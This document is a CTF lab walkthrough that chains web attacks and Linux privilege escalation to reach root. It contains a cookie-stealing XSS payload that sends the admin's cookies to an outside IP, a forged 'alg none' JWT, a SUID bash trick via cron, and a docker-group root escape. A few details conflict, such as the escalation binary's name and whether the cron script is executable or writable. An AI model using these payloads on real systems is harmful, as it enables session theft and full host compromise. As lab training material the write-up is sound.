Tags: #CyberSecurity #Hacking #Infosec #PenetrationTesting

Created by: Tuncay Sahibli


Contents:
1.1. -------------   CTF Objective and Prerequisites 
1.2. -------------   Reconnaissance & Network Scanning & Rabbit holes
2.1. -------------   Web Application Analysis & Initial Access
2.2 --------------   Stored XSS
3.1 --------------   Vertical Privilege Escalation to memmedov
3.2 --------------   Vertical Privilege Escalation to eliot
4 --------------      Root Privilege Escalation
5 --------------      Summary




1.1	CTF Objective and Prerequisites

Objective
The primary goal of this CTF is to perform a comprehensive penetration test on the provided target system. The intended attack path focuses on the proper 
utilization of web attacks, accurate analysis of the web application, and the refinement of privilege escalation skills to gain full system access.

Prerequisites
To fully understand and replicate the steps in this walkthrough, familiarity with the following concepts and tools is required:
•	Directory Enumeration: Tools utilized to brute-force and discover hidden directories or files on web servers.
•	Network Scanning: Industry-standard tools used to discover open ports, active services, and their specific versions on a target network.
•	Web Application Analysis: The ability to inspect source code, understand application logic, and identify misconfigurations.
•	Web Attacks: Understanding and exploiting common vulnerabilities such as Cross-Site Scripting (XSS), JSON Web Token (JWT) flaws, and OS Command Injection.
•	Privilege Escalation: The methodology of identifying security weaknesses in system configurations to move vertically or laterally within the target environment.


1.2	Reconnaissance & Network Scanning & Rabbit holes

We initiated the enumeration phase by scanning the target IP address (192.168.228.129) to discover open ports and running services. The scan revealed an 
unusually high number of open ports (more than 10).
 

During our investigation of these open ports (specifically 7200, 9444, 9999, 11333, 12345, 12353, 12900, 19918, 20021, 20072, 23900, 34111, 54321, and 55443), 
we discovered that they all hosted the exact same interface.
 
Upon inspecting the HTML source code of these pages, we found that the same SSH private key was embedded across all of them. However, after further attempts, 
we concluded that these were all rabbit holes.
 

Port 41041 also appeared different at first glance, but it ultimately turned out to be another rabbit hole.
 

Following this, we performed a directory scan, which successfully uncovered an /admin/login page. Upon inspecting the source code of this specific page, we 
discovered hidden user credentials exposed in plain text.
  
We attempted to authenticate via SSH using these newly found credentials. While the login was successful, the terminal session instantly closed, and the 
connection dropped no matter what command was entered. We quickly realized this was yet another rabbit hole.
 
Finally, when we investigated port 13377, we encountered a very detailed and well-designed web application interface. This was the actual target we had been 
looking for!
 


2.1 Web Application Analysis
We began our web application analysis by inspecting the initial landing page on port 13377.

Initially, we tested for a brute-force attack vector using the most common usernames, but the application consistently returned an "incorrect username or password"
error. We also navigated to the "Forgot password" section, but it was non-functional.
Next, we proceeded to the "Sign up" section and successfully registered a new account using the credentials user:user. When we attempted to register with
admin:admin, the application returned a message indicating that such a user already exists. While inspecting the HTML source code, we noticed a small hint 
referencing an XSS vulnerability.
 
Upon logging in as user:user, we discovered an input parameter on the dashboard.

 
In the top right corner, the admin's status was visible. Noticing that the admin frequently went online and offline, we deduced that a Stored XSS attack could be
used to steal the admin's session cookies. By inspecting the application using Developer Tools, we confirmed that the HttpOnly and SameSite flags were not active 
on the cookies. To verify the vulnerability, we injected the payload <script>alert(1)</script> into the input parameter and successfully confirmed the presence
of Reflected XSS.
 
2.2 Stored XSS
After performing three searches in the input field, a "Contact with admin" button appeared in the bottom right corner. Clicking this button opened a page where 
we could send a message directly to the admin. The page explicitly emphasized that the admin reviews these messages every minute.
 

The input field required us to submit a URL starting with http://127.0.0.1:13377/index.php?search=, otherwise, the application returned an error. It is 
practically impossible for a human admin to be active every single minute; therefore, we deduced that a bot was automatically executing and reviewing our 
submitted messages.
By appending our own IP address to the payload, the bot would send a request back to us using the admin's session. Since the HttpOnly flag was set to false, we 
could successfully steal the session cookie. We crafted the following payload:
http://127.0.0.1:13377/index.php?search=<img src=x onerror="new Image().src='http://192.168.228.128:4444/?c='.concat(document.cookie)">

In this payload, we utilized the <img> tag to bypass browser protections and input filters. Using the onerror event, the admin's bot executes our link. We 
started a Netcat listener (nc -lvnp 4444) to monitor our port. Within a minute, the incoming request arrived, and we successfully captured the cookie along 
with the flag.
 
Flag1= THM{W4s_th3_cooki3_st0l3n_by_y0u?}
 

Finally, we opened the Developer Tools (F12), replaced our session cookie with the stolen admin cookie, and successfully logged in as the admin user.
 



2.3 JWT Bypass & OS Command Injection

We gained access to the System Management page since we were logged in as the admin user. The interface contained a search input field; however, 
regardless of what we typed as the admin, it returned an error.
 
While inspecting the HTML source code, we noticed a hint left in the comments.
 

To inspect the request being sent when submitting a query, we utilized Burp Suite. We observed that the request body contained the command, its 
execution parameter, and a JWT token.
 

We navigated to jwt.io and analyzed the token. We discovered that the JWT was authenticated with the admin username. We changed the username value to 
Aysel and successfully bypassed the JWT to execute our command. 

The modified JWT was: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6IkF5c2VsIn0.

By executing ls ../, we discovered user information in the parent directory.
 
Reading the contents of the file, we extracted the credentials www-data:valehmellimsalam. We then used these credentials to authenticate via SSH and 
successfully gained access to the system!
 


3.1. Vertical Privilege Escalation to memmedov

After gaining initial access as www-data, our first objective was to locate the second flag. We used the find command to search the entire file system for 
flag2.txt:
find / -name flag2.txt 2>/dev/null
The command returned the path /var/www/ctf/flag2.txt. However, upon reading the contents of this file, we were greeted with a troll message: 
"Not that easy dude :)"  
This indicated that we had found a decoy flag.

Remembering the hints provided in the lab, we decided to list the contents of the directory using ls -la. This revealed a hidden file named .flag2.txt 
in the same directory. Reading this hidden file successfully provided us with the real Flag 2 
 
Flag2 = THM{v4l3h_m33l1m_n3c3s1z}

With the flag captured, we proceeded with privilege escalation. We checked standard vectors such as sudo -l, cron jobs, SUID binaries, and kernel versions,
but none yielded a direct path. We then decided to enumerate Linux capabilities by running getcap -r / 2>/dev/null.

The scan revealed a highly suspicious capability on a custom binary /usr/local/bin/switch-to-memmedov cap_setuid=ep
 
This meant the binary could execute Python with the ability to change its User ID (UID). In this case, simply go to /usr/local/bin and execute the 
`switch-to-memmedov` file. Once executed, switch to the `memmedov` user.

Because this method only changes the UID at the process level, we navigated to /home/memmedov and found a file named my-password. Reading its contents 
gave us the credentials memmedov:dovsaneli. We then used the su memmedov command to fully authenticate and stabilize our session as the memmedov user 
 

Now operating as memmedov, we needed to locate the third flag. We utilized the find command again:
find / -name *flag3.txt* 2>/dev/null
This led us to a deeply nested directory: /home/memmedov/desktop/user/pin/share/dont/enter/inside/. 
Listing the directory contents revealed two files: dont_readme.txt and flag3.txt. We read both files. The dont_readme.txt contained another troll message 
("just a waste of a time :/"), but flag3.txt contained the actual flag 
 

Flag3 = THM{h1dd3n_d33p_1n_th3_d1r3ct0r13s}


3.2 Vertical Privilege Escalation to eliot
While operating as memmedov, we noticed a pre-installed linpeas.sh script in the user's home directory. We executed the script to automate the local 
enumeration and analyze system vulnerabilities. The analysis revealed a highly suspicious cron job configured in /etc/cron.d/eliot-backup.

Upon inspecting the cron job, we observed that it executed the script /opt/backup-scripts/eliot-backup.sh every single minute as the eliot user. Crucially, 
checking the file permissions with ls -la showed that the script was globally executable (-r-xr-xr-x).

First, let's read what the script does:
#!/bin/bash
cp /bin/bash /tmp/eliotbash
chmod 4755 /tmp/eliotbash

It copies the `/bin/bash` binary to the `/tmp` directory and sets SUID permissions on it. By executing this command, we can switch to the `eliot` user:

/tmp/eliotbash -p 

We verified that the file was created. We executed it with the -p flag to preserve the elevated privileges, successfully spawning a shell with eliot's 
effective UID euid=1000(eliot)

 

To stabilize our access, we navigated back to eliot's home directory, found a file named my-password, and used its contents to switch users via su eliot. 
Finally, we listed the directory contents, located flag4.txt, and read it 
 
Flag4 = THM{3l10t_us3r_pr1v1l3g3_f0und}

4. Root Privilege Escalation

After gaining access as the eliot user, we ran the id command to check our group memberships. The output revealed a critical misconfiguration: eliot was a 
member of the docker group (groups=1000(eliot),...,135(docker)).

Being in the docker group is equivalent to having root privileges, as it allows a user to mount the host's root filesystem into a container and bypass standard 
permission controls. We exploited this by running the following command:
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

This command spawned an Alpine container, mounted the host's root directory (/) to the container's /mnt directory, and used chroot to change the root directory, 
effectively dropping us into a shell with uid=0(root) 
 
With full root access, we navigated to the /root directory. Listing the contents revealed the final flag5.txt file alongside some other system files. 
Reading the flag successfully completed the lab 
 
Flag5 = THM{r00t_pr1v_3sc_n4n0_m4st3r}


5. Summary

This CTF lab demonstrated a comprehensive and realistic attack chain, emphasizing the critical importance of secure web application development and proper 
Linux system administration.
The engagement began with reconnaissance, which involved navigating through several intentional rabbit holes before identifying the main web application on 
port 13377. By discovering a Stored XSS vulnerability, we bypassed input filters using an <img> tag payload to steal the admin's session cookie, allowing us to 
authenticate as an administrator.
Once inside the admin panel, we analyzed the application's traffic, bypassed a weak JWT authentication mechanism, and exploited an OS Command Injection 
vulnerability to gain initial foothold access as the www-data user.
The privilege escalation phase required exploiting multiple distinct misconfigurations across different users:

1.	Capabilities: A custom Python binary (python3-admin) possessed the cap_setuid capability, allowing us to elevate our privileges to the memmedov user.
2.	Writable Cron Jobs: A globally writable cron script executed by the eliot user allowed us to hijack the execution flow, create a SUID bash binary,and escalate
to the eliot user.
3.	Docker Group Membership: The eliot user was part of the docker group, which enabled us to perform a container breakout by mounting the host's root filesystem
and gaining full root access.

By chaining these vulnerabilities together, we successfully compromised the entire system and captured all flags, highlighting the severe risks of misconfigured 
permissions and insecure web application logic.

